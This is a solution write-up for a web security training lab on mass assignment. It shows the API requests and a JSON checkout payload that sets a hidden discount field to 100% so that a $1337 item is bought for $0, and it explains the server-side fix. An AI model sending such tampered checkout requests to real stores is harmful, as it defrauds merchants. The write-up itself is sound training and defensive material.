# Lab: Exploiting a mass assignment vulnerability

- **Lab Name:** Exploiting a mass assignment vulnerability
- **Vulnerability Type:** API Testing — mass assignment (extra JSON fields accepted at checkout)
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0a9d003803c76e19802d21e000ea003e.web-security-academy.net/
- **Endpoint:** `POST /api/checkout` (documented at `GET /api`)

## Solution

1. Log in as `wiener:peter`, add the Lightweight "l33t" Leather Jacket (product 1, $1337.00) to the basket (`POST /cart`, `productId=1`, `quantity=1`). Wiener's store credit ($100) is not enough to buy it.
2. The API docs (`GET /api`) list `POST /checkout`. Fetch the current order:
   ```
   GET /api/checkout
   ```
   Response: `{"chosen_discount":{"percentage":0},"chosen_products":[{"product_id":"1","name":"Lightweight \"l33t\" Leather Jacket","quantity":1,"item_price":133700}]}`
   The GET response contains a `chosen_discount` parameter that the normal POST request does not send — the server accepts it anyway.
3. Send the checkout with a 100% discount:
   ```
   POST /api/checkout
   Content-Type: application/json
   {"chosen_discount":{"percentage":100},"chosen_products":[{"product_id":"1","quantity":1}]}
   ```
   Response: `201 Created` — the order goes through for $0.00 and the banner verifies. (A non-number discount value, e.g. `"x"`, errors — the value is genuinely processed, not ignored.)

## Practical Explanation

The checkout API binds the incoming JSON to an order object, and it binds *every* field it recognises — including `chosen_discount`, which the UI never sends. The GET endpoint leaks the field's existence (it returns the full order structure), and the POST endpoint trusts whatever discount the client claims. The fix is an allowlist: the server should only accept the fields the checkout actually needs (products + quantities) and compute the discount itself from its own rules.

## Lessons Learned

- Compare GET and POST shapes for the same resource: a field that appears in a GET response but not in the UI's POST is a mass-assignment candidate.
- Never trust client-supplied money fields (price, discount, quantity, total). Recompute totals server-side from the database.
- Frameworks that auto-bind JSON to objects make this easy to introduce — always use an explicit allowlist / DTO for user input.
- A `201 Created` on a $0 order for a $1337 item is the proof: the discount was applied, not ignored.
